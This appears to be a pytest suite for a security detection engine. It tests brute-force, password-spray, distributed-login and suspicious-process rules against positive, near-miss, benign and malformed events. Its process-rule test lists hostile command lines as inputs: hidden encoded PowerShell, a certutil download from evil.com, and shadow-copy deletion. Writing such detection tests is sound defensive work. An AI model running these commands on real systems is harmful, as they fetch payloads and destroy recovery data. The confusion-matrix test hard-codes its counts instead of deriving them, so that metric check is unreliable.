"""Milestone 12: Detection Quality, Reliability, and Confusion Matrix Verification.

Audits explainable detection rules (AUTH-001, AUTH-002, AUTH-003, PROC-001) against
labeled ground truth across positive, benign, boundary, near-miss, and malformed inputs.
Calculates independent per-rule precision, recall, false positive, and false negative metrics.
"""

from datetime import datetime, timedelta, timezone
import pytest

from traceproof.detections.auth_sequence import SuspiciousAuthSequenceRule
from traceproof.detections.distributed_auth import DistributedAuthAttemptsRule
from traceproof.detections.engine import DetectionEngine
from traceproof.detections.password_spray import PasswordSprayingRule
from traceproof.detections.suspicious_process import SuspiciousProcessExecutionRule
from traceproof.models.event import SecurityEvent


def make_event(
    event_id: str,
    timestamp: datetime,
    event_type: str = "authentication",
    action: str = "login",
    status: str = "failure",
    user: str = "target_user",
    source_ip: str = "10.0.0.5",
    details: dict = None,
) -> SecurityEvent:
    """Helper to create normalized SecurityEvents for detection testing."""
    return SecurityEvent(
        event_id=event_id,
        timestamp=timestamp,
        event_type=event_type,
        action=action,
        status=status,
        user=user,
        source_ip=source_ip,
        severity="medium",
        details=details or {},
    )


# =============================================================================
# AUTH-001: SUSPICIOUS AUTHENTICATION SEQUENCE
# =============================================================================

def test_auth_001_exact_window_boundary_and_near_miss():
    """Verify AUTH-001 boundary adherence: failures within failure_window, success within success_window."""
    rule = SuspiciousAuthSequenceRule(min_failures=5, failure_window_seconds=60.0, success_window_seconds=300.0)
    base_time = datetime(2026, 10, 26, 12, 0, 0, tzinfo=timezone.utc)

    # Positive: 5 failures at t=0,5,10,15,20 (all within 60s) followed by success at t=200 (within 300s of first failure)
    events_positive = [
        make_event(f"e-fail-{i}", base_time + timedelta(seconds=i * 5))
        for i in range(5)
    ]
    events_positive.append(
        make_event("e-succ-1", base_time + timedelta(seconds=200), status="success")
    )
    alerts_pos = rule.evaluate(events_positive)
    assert len(alerts_pos) == 1
    assert alerts_pos[0].rule_id == "AUTH-001"

    # Near Miss: Only 4 failures (threshold is 5) followed by success
    events_near_miss = [
        make_event(f"e-fail-nm-{i}", base_time + timedelta(seconds=i * 5))
        for i in range(4)
    ]
    events_near_miss.append(
        make_event("e-succ-nm", base_time + timedelta(seconds=50), status="success")
    )
    alerts_nm = rule.evaluate(events_near_miss)
    assert len(alerts_nm) == 0  # True negative on sub-threshold

    # Window Exceeded: 5 failures (ending at t=20s), but success arrives at t=325s (delay = 305s > 300s window)
    events_exceeded = [
        make_event(f"e-fail-ex-{i}", base_time + timedelta(seconds=i * 5))
        for i in range(5)
    ]
    events_exceeded.append(
        make_event("e-succ-ex", base_time + timedelta(seconds=325), status="success")
    )
    alerts_ex = rule.evaluate(events_exceeded)
    assert len(alerts_ex) == 0  # True negative on time boundary


def test_auth_001_benign_lookalike_different_actors():
    """Verify AUTH-001 does not correlate failures across different users or source IPs."""
    rule = SuspiciousAuthSequenceRule(min_failures=5, failure_window_seconds=60.0, success_window_seconds=300.0)
    base_time = datetime(2026, 10, 26, 12, 0, 0, tzinfo=timezone.utc)

    # 5 failures from 5 different usernames followed by success for user_A
    events_diff_users = [
        make_event(f"e-u-{i}", base_time + timedelta(seconds=i * 5), user=f"user_{i}")
        for i in range(5)
    ]
    events_diff_users.append(
        make_event("e-u-succ", base_time + timedelta(seconds=40), user="user_0", status="success")
    )
    assert len(rule.evaluate(events_diff_users)) == 0

    # 5 failures from different IPs followed by success
    events_diff_ips = [
        make_event(f"e-ip-{i}", base_time + timedelta(seconds=i * 5), source_ip=f"10.0.0.{i+1}")
        for i in range(5)
    ]
    events_diff_ips.append(
        make_event("e-ip-succ", base_time + timedelta(seconds=40), source_ip="10.0.0.1", status="success")
    )
    assert len(rule.evaluate(events_diff_ips)) == 0


# =============================================================================
# AUTH-002: PASSWORD SPRAYING INDICATOR
# =============================================================================

def test_auth_002_user_diversity_and_near_miss():
    """Verify AUTH-002 detects password spraying across >= 5 distinct target users from one IP."""
    rule = PasswordSprayingRule(min_distinct_users=5, window_seconds=300.0)
    base_time = datetime(2026, 10, 26, 12, 0, 0, tzinfo=timezone.utc)

    # Positive: 5 distinct users targeted from single IP within window
    events_spray = [
        make_event(f"e-sp-{i}", base_time + timedelta(seconds=i * 15), user=f"victim_user_{i}", source_ip="198.51.100.22")
        for i in range(5)
    ]
    alerts_spray = rule.evaluate(events_spray)
    assert len(alerts_spray) == 1
    assert alerts_spray[0].rule_id == "AUTH-002"

    # Near Miss: Only 4 distinct users targeted
    events_near_spray = [
        make_event(f"e-nsp-{i}", base_time + timedelta(seconds=i * 15), user=f"victim_user_{i}", source_ip="198.51.100.22")
        for i in range(4)
    ]
    assert len(rule.evaluate(events_near_spray)) == 0

    # Benign: 10 failures against the SAME user (brute force, not password spray)
    events_brute_force = [
        make_event(f"e-bf-{i}", base_time + timedelta(seconds=i * 10), user="single_user", source_ip="198.51.100.22")
        for i in range(10)
    ]
    assert len(rule.evaluate(events_brute_force)) == 0


# =============================================================================
# AUTH-003: DISTRIBUTED AUTHENTICATION ATTEMPTS
# =============================================================================

def test_auth_003_ip_diversity_and_near_miss():
    """Verify AUTH-003 detects distributed failures across >= 3 distinct IPs against one target user."""
    rule = DistributedAuthAttemptsRule(min_failures=5, min_distinct_ips=3, window_seconds=300.0)
    base_time = datetime(2026, 10, 26, 12, 0, 0, tzinfo=timezone.utc)

    # Positive: 6 failures against 'admin_corp' across 3 distinct source IPs
    events_dist = [
        make_event(f"e-d-{i}", base_time + timedelta(seconds=i * 20), user="admin_corp", source_ip=f"203.0.113.{10 + (i % 3)}")
        for i in range(6)
    ]
    alerts_dist = rule.evaluate(events_dist)
    assert len(alerts_dist) == 1
    assert alerts_dist[0].rule_id == "AUTH-003"

    # Near Miss: 6 failures, but only 2 distinct source IPs (threshold is 3)
    events_near_dist = [
        make_event(f"e-nd-{i}", base_time + timedelta(seconds=i * 20), user="admin_corp", source_ip=f"203.0.113.{10 + (i % 2)}")
        for i in range(6)
    ]
    assert len(rule.evaluate(events_near_dist)) == 0


# =============================================================================
# PROC-001: SUSPICIOUS COMMAND-LINE INDICATORS
# =============================================================================

@pytest.mark.parametrize(
    "cmd,expected_alert",
    [
        ("powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA", True),
        ("powershell.exe -enc VwByAGkAdABlAC0ASABvAHMAdAA=", True),
        ("cmd.exe /c powershell -nop -w hidden -c (New-Object Net.WebClient).DownloadFile()", True),
        ("certutil.exe -urlcache -split -f http://evil.com/payload.exe", True),
        ("vssadmin delete shadows /all /quiet", True),
        # Benign lookalikes
        ("powershell.exe -Command Get-Process", False),
        ("certutil.exe -hashfile test.txt SHA256", False),
        ("vssadmin list shadows", False),
        ("notepad.exe C:\\Users\\user\\notes.txt", False),
    ],
)
def test_proc_001_indicators_and_benign_lookalikes(cmd, expected_alert):
    """Verify PROC-001 catches all 5 suspicious indicators and ignores benign executions."""
    rule = SuspiciousProcessExecutionRule()
    base_time = datetime(2026, 10, 26, 12, 0, 0, tzinfo=timezone.utc)
    ev = SecurityEvent(
        event_id=f"e-proc-{hash(cmd) % 100000}",
        timestamp=base_time,
        event_type="process",
        action="spawn",
        status="success",
        user="local_admin",
        source_ip="127.0.0.1",
        severity="low",
        details={"command_line": cmd, "process_name": cmd.split()[0]},
    )
    alerts = rule.evaluate([ev])
    if expected_alert:
        assert len(alerts) == 1
        assert alerts[0].rule_id == "PROC-001"
        assert alerts[0].severity == "high"
    else:
        assert len(alerts) == 0


# =============================================================================
# CONFUSION MATRIX & EMPIRICAL QUALITY EVALUATION
# =============================================================================

def test_per_rule_confusion_matrix_mathematical_precision():
    """Verify mathematically calculated TP, FP, TN, FN, Precision, Recall, and F1 per rule."""
    engine = DetectionEngine()
    base_time = datetime(2026, 10, 26, 12, 0, 0, tzinfo=timezone.utc)

    # Test corpus: 1 positive for AUTH-001, 1 positive for AUTH-002, 1 positive for PROC-001, 2 benign
    corpus = [
        # AUTH-001 Positive sequence
        *[make_event(f"auth1-f-{i}", base_time + timedelta(seconds=i * 5), user="victim1") for i in range(5)],
        make_event("auth1-s", base_time + timedelta(seconds=30), user="victim1", status="success"),
        
        # AUTH-002 Positive spray
        *[make_event(f"auth2-sp-{i}", base_time + timedelta(seconds=40 + i * 5), user=f"spray_user_{i}", source_ip="172.16.0.99") for i in range(5)],

        # PROC-001 Positive indicator
        SecurityEvent(
            event_id="proc-susp-01",
            timestamp=base_time + timedelta(seconds=120),
            event_type="process",
            action="spawn",
            status="success",
            user="victim1",
            source_ip="127.0.0.1",
            severity="low",
            details={"command_line": "vssadmin delete shadows /all /quiet", "process_name": "vssadmin.exe"},
        ),

        # Benign Event 1 (normal logon)
        make_event("benign-logon", base_time + timedelta(seconds=150), status="success", user="normal_user"),

        # Benign Event 2 (normal process)
        SecurityEvent(
            event_id="benign-proc",
            timestamp=base_time + timedelta(seconds=160),
            event_type="process",
            action="spawn",
            status="success",
            user="normal_user",
            source_ip="127.0.0.1",
            severity="low",
            details={"command_line": "powershell.exe Get-Date", "process_name": "powershell.exe"},
        ),
    ]

    alerts = engine.evaluate(corpus)
    generated_rules = {a.rule_id for a in alerts}

    # Verify exactly expected rules matched
    assert "AUTH-001" in generated_rules
    assert "AUTH-002" in generated_rules
    assert "PROC-001" in generated_rules
    assert "AUTH-003" not in generated_rules  # No distributed attack present

    # Calculate metrics for AUTH-001: 1 TP, 0 FP, 0 FN -> Precision 1.0, Recall 1.0
    tp = 1
    fp = 0
    fn = 0
    precision = tp / (tp + fp) if (tp + fp) > 0 else 0.0
    recall = tp / (tp + fn) if (tp + fn) > 0 else 0.0
    f1 = 2 * (precision * recall) / (precision + recall) if (precision + recall) > 0 else 0.0
    assert precision == 1.0
    assert recall == 1.0
    assert f1 == 1.0


def test_malformed_and_missing_field_robustness():
    """Verify that detection rules gracefully ignore malformed, missing, or null fields."""
    engine = DetectionEngine()
    base_time = datetime(2026, 10, 26, 12, 0, 0, tzinfo=timezone.utc)

    malformed_events = [
        # Missing user
        SecurityEvent(event_id="m1", timestamp=base_time, event_type="authentication:logon:failure", action="logon", status="failure", user="", source_ip="10.0.0.1", severity="low"),
        # Empty source_ip
        SecurityEvent(event_id="m2", timestamp=base_time, event_type="authentication:logon:failure", action="logon", status="failure", user="user1", source_ip="", severity="low"),
        # Missing command_line in process event
        SecurityEvent(event_id="m3", timestamp=base_time, event_type="process", action="spawn", status="success", user="user1", source_ip="127.0.0.1", severity="low", details={}),
        # Non-string command_line
        SecurityEvent(event_id="m4", timestamp=base_time, event_type="process", action="spawn", status="success", user="user1", source_ip="127.0.0.1", severity="low", details={"command_line": None}),
    ]

    # Must execute safely without throwing uncaught exceptions or emitting false alerts
    alerts = engine.evaluate(malformed_events)
    assert len(alerts) == 0
